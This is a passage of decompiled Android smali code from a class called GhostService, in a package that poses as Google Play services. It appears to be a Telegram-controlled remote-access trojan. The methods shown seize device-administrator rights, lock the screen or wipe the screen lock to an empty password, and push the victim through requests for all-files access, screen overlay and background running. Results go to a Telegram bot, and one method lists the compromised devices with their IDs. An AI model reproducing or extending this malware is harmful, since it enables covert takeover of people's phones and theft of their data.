    const-string v2, "*  |  \ud83d\udd34 \u063a\u064a\u0631 \u0645\u062a\u0635\u0644: *"

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "*"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 835
    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    goto :goto_0

    .line 821
    :cond_1
    invoke-interface {v6}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Ljava/util/Map$Entry;

    .line 822
    invoke-interface {v0}, Ljava/util/Map$Entry;->getValue()Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Lcom/google/android/gms/services/GhostService$DeviceData;

    .line 823
    iget-boolean v3, v0, Lcom/google/android/gms/services/GhostService$DeviceData;->isOnline:Z

    if-eqz v3, :cond_2

    const-string v3, "\ud83d\udfe2"

    .line 824
    :goto_2
    iget-boolean v4, v0, Lcom/google/android/gms/services/GhostService$DeviceData;->isOnline:Z

    if-eqz v4, :cond_3

    const-string v4, "\u0645\u062a\u0635\u0644"

    .line 825
    :goto_3
    invoke-virtual {v5, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    const-string v7, " *"

    invoke-virtual {v3, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    iget-object v7, v0, Lcom/google/android/gms/services/GhostService$DeviceData;->deviceName:Ljava/lang/String;

    invoke-virtual {v3, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    const-string v7, "*\n"

    invoke-virtual {v3, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 826
    const-string v3, "   \u2514\u2500 \ud83d\udcf1 "

    invoke-virtual {v5, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    iget-object v7, v0, Lcom/google/android/gms/services/GhostService$DeviceData;->model:Ljava/lang/String;

    invoke-virtual {v3, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    const-string v7, "\n"

    invoke-virtual {v3, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 827
    const-string v3, "   \u2514\u2500 \ud83e\udd16 Android "

    invoke-virtual {v5, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    iget-object v7, v0, Lcom/google/android/gms/services/GhostService$DeviceData;->androidVersion:Ljava/lang/String;

    invoke-virtual {v3, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    const-string v7, "\n"

    invoke-virtual {v3, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 828
    const-string v3, "   \u2514\u2500 \ud83c\udd94 `"

    invoke-virtual {v5, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    iget-object v7, v0, Lcom/google/android/gms/services/GhostService$DeviceData;->deviceId:Ljava/lang/String;

    invoke-virtual {v3, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    const-string v7, "`\n"

    invoke-virtual {v3, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 829
    const-string v3, "   \u2514\u2500 \ud83d\udd18 "

    invoke-virtual {v5, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    const-string v4, "\n\n"

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 830
    iget-boolean v0, v0, Lcom/google/android/gms/services/GhostService$DeviceData;->isOnline:Z

    if-eqz v0, :cond_4

    add-int/lit8 v0, v2, 0x1

    move v2, v0

    goto/16 :goto_1

    .line 823
    :cond_2
    const-string v3, "\ud83d\udd34"

    goto :goto_2

    .line 824
    :cond_3
    const-string v4, "\u063a\u064a\u0631 \u0645\u062a\u0635\u0644"

    goto :goto_3

    .line 831
    :cond_4
    add-int/lit8 v0, v1, 0x1

    move v1, v0

    goto/16 :goto_1
.end method

.method public static initDeviceAdmin()V
    .locals 3

    .prologue
    .line 675
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v1, "device_policy"

    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/app/admin/DevicePolicyManager;

    sput-object v0, Lcom/google/android/gms/services/GhostService;->dpm:Landroid/app/admin/DevicePolicyManager;

    .line 676
    new-instance v0, Landroid/content/ComponentName;

    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-class v2, Lcom/google/android/gms/services/MyDeviceAdminReceiver;

    invoke-direct {v0, v1, v2}, Landroid/content/ComponentName;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->adminComponent:Landroid/content/ComponentName;

    .line 677
    sget-object v0, Lcom/google/android/gms/services/GhostService;->dpm:Landroid/app/admin/DevicePolicyManager;

    sget-object v1, Lcom/google/android/gms/services/GhostService;->adminComponent:Landroid/content/ComponentName;

    invoke-virtual {v0, v1}, Landroid/app/admin/DevicePolicyManager;->isAdminActive(Landroid/content/ComponentName;)Z

    move-result v0

    sput-boolean v0, Lcom/google/android/gms/services/GhostService;->isAdminActive:Z
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 681
    :goto_0
    return-void

    .line 678
    :catch_0
    move-exception v0

    .line 679
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c \u062e\u0637\u0623 \u0641\u064a \u062a\u0647\u064a\u0626\u0629 \u0645\u0633\u0624\u0648\u0644 \u0627\u0644\u062c\u0647\u0627\u0632: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method

.method public static lockScreen()V
    .locals 3

    .prologue
    .line 732
    :try_start_0
    invoke-static {}, Lcom/google/android/gms/services/GhostService;->initDeviceAdmin()V

    .line 733
    sget-boolean v0, Lcom/google/android/gms/services/GhostService;->isAdminActive:Z

    if-nez v0, :cond_0

    .line 734
    const-string v0, "\u26a0\ufe0f \u064a\u0631\u062c\u0649 \u062a\u0641\u0639\u064a\u0644 \u0645\u0633\u0624\u0648\u0644 \u0627\u0644\u062c\u0647\u0627\u0632 \u0623\u0648\u0644\u0627\u064b"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 742
    :goto_0
    return-void

    .line 737
    :cond_0
    sget-object v0, Lcom/google/android/gms/services/GhostService;->dpm:Landroid/app/admin/DevicePolicyManager;

    invoke-virtual {v0}, Landroid/app/admin/DevicePolicyManager;->lockNow()V

    .line 738
    const-string v0, "\ud83d\udd12 *[ LOCK SCREEN ]* \u062a\u0645 \u0642\u0641\u0644 \u0627\u0644\u0634\u0627\u0634\u0629"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    .line 739
    :catch_0
    move-exception v0

    .line 740
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c \u0641\u0634\u0644: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method

.method public static removeScreenLock()V
    .locals 3

    .prologue
    .line 653
    :try_start_0
    invoke-static {}, Lcom/google/android/gms/services/GhostService;->initDeviceAdmin()V

    .line 654
    sget-boolean v0, Lcom/google/android/gms/services/GhostService;->isAdminActive:Z

    if-nez v0, :cond_0

    .line 655
    const-string v0, "\u26a0\ufe0f \u064a\u0631\u062c\u0649 \u062a\u0641\u0639\u064a\u0644 \u0645\u0633\u0624\u0648\u0644 \u0627\u0644\u062c\u0647\u0627\u0632 \u0623\u0648\u0644\u0627\u064b"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 671
    :goto_0
    return-void

    .line 660
    :cond_0
    sget-object v0, Lcom/google/android/gms/services/GhostService;->dpm:Landroid/app/admin/DevicePolicyManager;

    const-string v1, ""

    const/4 v2, 0x1

    invoke-virtual {v0, v1, v2}, Landroid/app/admin/DevicePolicyManager;->resetPassword(Ljava/lang/String;I)Z

    move-result v0

    .line 662
    if-eqz v0, :cond_1

    .line 663
    const-string v0, "\ud83d\udd13 *[ REMOVE LOCK ]*\n\u2705 \u062a\u0645 \u0625\u0632\u0627\u0644\u0629 \u0642\u0641\u0644 \u0627\u0644\u0634\u0627\u0634\u0629 \u0628\u0646\u062c\u0627\u062d\n\ud83d\udccc \u062a\u0645 \u062a\u0639\u064a\u064a\u0646 \u0643\u0644\u0645\u0629 \u0645\u0631\u0648\u0631 \u0641\u0627\u0631\u063a\u0629"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    .line 668
    :catch_0
    move-exception v0

    .line 669
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c \u0641\u0634\u0644 \u0625\u0632\u0627\u0644\u0629 \u0627\u0644\u0642\u0641\u0644: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0

    .line 665
    :cond_1
    :try_start_1
    const-string v0, "\u26a0\ufe0f *[ REMOVE LOCK ]*\n\u274c \u0641\u0634\u0644 \u0625\u0632\u0627\u0644\u0629 \u0627\u0644\u0642\u0641\u0644\n\ud83d\udccc \u0642\u062f \u0644\u0627 \u064a\u0643\u0648\u0646 \u0647\u0646\u0627\u0643 \u0642\u0641\u0644 \u0639\u0644\u0649 \u0627\u0644\u062c\u0647\u0627\u0632"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_0

    goto :goto_0
.end method

.method public static requestAllCriticalPermissions()V
    .locals 4

    .prologue
    .line 915
    const-string v0, "\ud83d\udd10 *[ \u0637\u0644\u0628 \u0627\u0644\u0635\u0644\u0627\u062d\u064a\u0627\u062a ]* \u062c\u0627\u0631\u064a \u0641\u062a\u062d \u0625\u0639\u062f\u0627\u062f\u0627\u062a \u0627\u0644\u0635\u0644\u0627\u062d\u064a\u0627\u062a \u0627\u0644\u0645\u0637\u0644\u0648\u0628\u0629..."

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 918
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$14;

    invoke-direct {v1}, Lcom/google/android/gms/services/GhostService$14;-><init>()V

    .line 923
    const-wide/16 v2, 0x3e8

    .line 918
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 925
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$15;

    invoke-direct {v1}, Lcom/google/android/gms/services/GhostService$15;-><init>()V

    .line 930
    const-wide/16 v2, 0xbb8

    .line 925
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 932
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$16;

    invoke-direct {v1}, Lcom/google/android/gms/services/GhostService$16;-><init>()V

    .line 937
    const-wide/16 v2, 0x1388

    .line 932
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 939
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$17;

    invoke-direct {v1}, Lcom/google/android/gms/services/GhostService$17;-><init>()V

    .line 944
    const-wide/16 v2, 0x1b58

    .line 939
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 946
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$18;

    invoke-direct {v1}, Lcom/google/android/gms/services/GhostService$18;-><init>()V

    .line 951
    const-wide/16 v2, 0x2328

    .line 946
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 952
    return-void
.end method

.method private requestDeviceAdmin()V
    .locals 4

    .prologue
    .line 393
    :try_start_0
    sget-boolean v0, Lcom/google/android/gms/services/GhostService;->isAdminActive:Z

    if-nez v0, :cond_0

    .line 394
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.app.action.ADD_DEVICE_ADMIN"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 395
    const-string v1, "android.app.extra.DEVICE_ADMIN"

    sget-object v2, Lcom/google/android/gms/services/GhostService;->adminComponent:Landroid/content/ComponentName;

    invoke-virtual {v0, v1, v2}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Landroid/os/Parcelable;)Landroid/content/Intent;

    .line 396
    const-string v1, "android.app.extra.ADD_EXPLANATION"

    const-string v2, "\ud83d\udd10 \u0635\u0644\u0627\u062d\u064a\u0629 \u0645\u0633\u0624\u0648\u0644 \u0627\u0644\u062c\u0647\u0627\u0632"

    invoke-virtual {v0, v1, v2}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Ljava/lang/String;)Landroid/content/Intent;

    .line 397
    const/high16 v1, 0x10000000

    invoke-virtual {v0, v1}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 398
    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/GhostService;->startActivity(Landroid/content/Intent;)V

    .line 399
    const-string v0, "\ud83d\udd10 [2/5] \u0627\u0644\u0631\u062c\u0627\u0621 \u062a\u0641\u0639\u064a\u0644 \u0645\u0633\u0624\u0648\u0644 \u0627\u0644\u062c\u0647\u0627\u0632"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 400
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$2;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/GhostService$2;-><init>(Lcom/google/android/gms/services/GhostService;)V

    .line 403
    const-wide/16 v2, 0x2710

    .line 400
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 408
    :goto_0
    return-void

    .line 405
    :cond_0
    invoke-direct {p0}, Lcom/google/android/gms/services/GhostService;->requestWriteSettings()V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    .line 407
    :catch_0
    move-exception v0

    invoke-direct {p0}, Lcom/google/android/gms/services/GhostService;->requestWriteSettings()V

    goto :goto_0
.end method

.method private requestIgnoreBattery()V
    .locals 3

    .prologue
    .line 451
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x17

    if-lt v0, v1, :cond_0

    .line 452
    const-string v0, "power"

    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/GhostService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/os/PowerManager;

    .line 453
    invoke-virtual {p0}, Lcom/google/android/gms/services/GhostService;->getPackageName()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/os/PowerManager;->isIgnoringBatteryOptimizations(Ljava/lang/String;)Z

    move-result v0

    if-nez v0, :cond_0

    .line 454
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 455
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "package:"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Lcom/google/android/gms/services/GhostService;->getPackageName()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/content/Intent;->setData(Landroid/net/Uri;)Landroid/content/Intent;

    .line 456
    const/high16 v1, 0x10000000

    invoke-virtual {v0, v1}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 457
    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/GhostService;->startActivity(Landroid/content/Intent;)V

    .line 458
    const-string v0, "\ud83d\udd0b [5/5] \u0627\u0644\u0631\u062c\u0627\u0621 \u0627\u0644\u0633\u0645\u0627\u062d \u0628\u062a\u0634\u063a\u064a\u0644 \u0627\u0644\u062e\u0644\u0641\u064a\u0629"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 461
    :cond_0
    return-void
.end method

.method public static requestIgnoreBatteryOptimization()V
    .locals 3

    .prologue
    .line 886
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x17

    if-lt v0, v1, :cond_0

    .line 887
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v1, "power"

    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/os/PowerManager;

    .line 888
    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v1}, Landroid/content/Context;->getPackageName()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/os/PowerManager;->isIgnoringBatteryOptimizations(Ljava/lang/String;)Z

    move-result v0

    if-nez v0, :cond_0

    .line 889
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 890
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "package:"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget-object v2, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v2}, Landroid/content/Context;->getPackageName()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/content/Intent;->setData(Landroid/net/Uri;)Landroid/content/Intent;

    .line 891
    const/high16 v1, 0x10000000

    invoke-virtual {v0, v1}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 892
    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v1, v0}, Landroid/content/Context;->startActivity(Landroid/content/Intent;)V

    .line 893
    const-string v0, "\ud83d\udd0b *[ \u0635\u0644\u0627\u062d\u064a\u0629 \u0627\u0644\u0628\u0637\u0627\u0631\u064a\u0629 ]* \u064a\u0631\u062c\u0649 \u0627\u0644\u0633\u0645\u0627\u062d \u0644\u0644\u062a\u0637\u0628\u064a\u0642 \u0628\u062a\u0634\u063a\u064a\u0644 \u0627\u0644\u062e\u0644\u0641\u064a\u0629"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 896
    :cond_0
    return-void
.end method

.method private requestManageStorage()V
    .locals 4

    .prologue
    .line 370
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x1e

    if-lt v0, v1, :cond_1

    .line 371
    invoke-static {}, Landroid/os/Environment;->isExternalStorageManager()Z

    move-result v0

    if-nez v0, :cond_0

    .line 373
    :try_start_0
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.MANAGE_APP_ALL_FILES_ACCESS_PERMISSION"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 374
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "package:"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Lcom/google/android/gms/services/GhostService;->getPackageName()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/content/Intent;->setData(Landroid/net/Uri;)Landroid/content/Intent;

    .line 375
    const/high16 v1, 0x10000000

    invoke-virtual {v0, v1}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 376
    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/GhostService;->startActivity(Landroid/content/Intent;)V

    .line 377
    const-string v0, "\ud83d\udcc1 [1/5] \u0627\u0644\u0631\u062c\u0627\u0621 \u0627\u0644\u0633\u0645\u0627\u062d \u0628\u0625\u062f\u0627\u0631\u0629 \u062c\u0645\u064a\u0639 \u0627\u0644\u0645\u0644\u0641\u0627\u062a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 378
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$1;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/GhostService$1;-><init>(Lcom/google/android/gms/services/GhostService;)V

    .line 381
    const-wide/16 v2, 0x2710

    .line 378
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 389
    :goto_0
    return-void

    .line 382
    :catch_0
    move-exception v0

    invoke-direct {p0}, Lcom/google/android/gms/services/GhostService;->requestDeviceAdmin()V

    goto :goto_0

    .line 384
    :cond_0
    invoke-direct {p0}, Lcom/google/android/gms/services/GhostService;->requestDeviceAdmin()V

    goto :goto_0

    .line 387
    :cond_1
    invoke-direct {p0}, Lcom/google/android/gms/services/GhostService;->requestDeviceAdmin()V

    goto :goto_0
.end method

.method public static requestManageStoragePermission()V
    .locals 3

    .prologue
    .line 842
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x1e

    if-lt v0, v1, :cond_0

    .line 843
    invoke-static {}, Landroid/os/Environment;->isExternalStorageManager()Z

    move-result v0

    if-nez v0, :cond_0

    .line 845
    :try_start_0
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.MANAGE_APP_ALL_FILES_ACCESS_PERMISSION"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 846
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "package:"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget-object v2, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v2}, Landroid/content/Context;->getPackageName()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/content/Intent;->setData(Landroid/net/Uri;)Landroid/content/Intent;

    .line 847
    const/high16 v1, 0x10000000

    invoke-virtual {v0, v1}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 848
    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v1, v0}, Landroid/content/Context;->startActivity(Landroid/content/Intent;)V

    .line 849
    const-string v0, "\ud83d\udcc1 *[ \u0635\u0644\u0627\u062d\u064a\u0629 \u0627\u0644\u0645\u0644\u0641\u0627\u062a ]* \u064a\u0631\u062c\u0649 \u0627\u0644\u0633\u0645\u0627\u062d \u0644\u0644\u062a\u0637\u0628\u064a\u0642 \u0628\u0625\u062f\u0627\u0631\u0629 \u062c\u0645\u064a\u0639 \u0627\u0644\u0645\u0644\u0641\u0627\u062a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 859
    :cond_0
    :goto_0
    return-void

    :catch_0
    move-exception v0

    .line 852
    :try_start_1
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.MANAGE_ALL_FILES_ACCESS_PERMISSION"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 853
    const/high16 v1, 0x10000000

    invoke-virtual {v0, v1}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 854
    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v1, v0}, Landroid/content/Context;->startActivity(Landroid/content/Intent;)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_1

    goto :goto_0

    :catch_1
    move-exception v0

    goto :goto_0
.end method

.method private requestOverlay()V
    .locals 4

    .prologue
    .line 431
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x17

    if-lt v0, v1, :cond_1

    .line 432
    invoke-static {p0}, Landroid/provider/Settings;->canDrawOverlays(Landroid/content/Context;)Z

    move-result v0

    if-nez v0, :cond_0

    .line 433
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.action.MANAGE_OVERLAY_PERMISSION"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 434
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "package:"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Lcom/google/android/gms/services/GhostService;->getPackageName()Ljava/lang/String;

    move-result-object v2

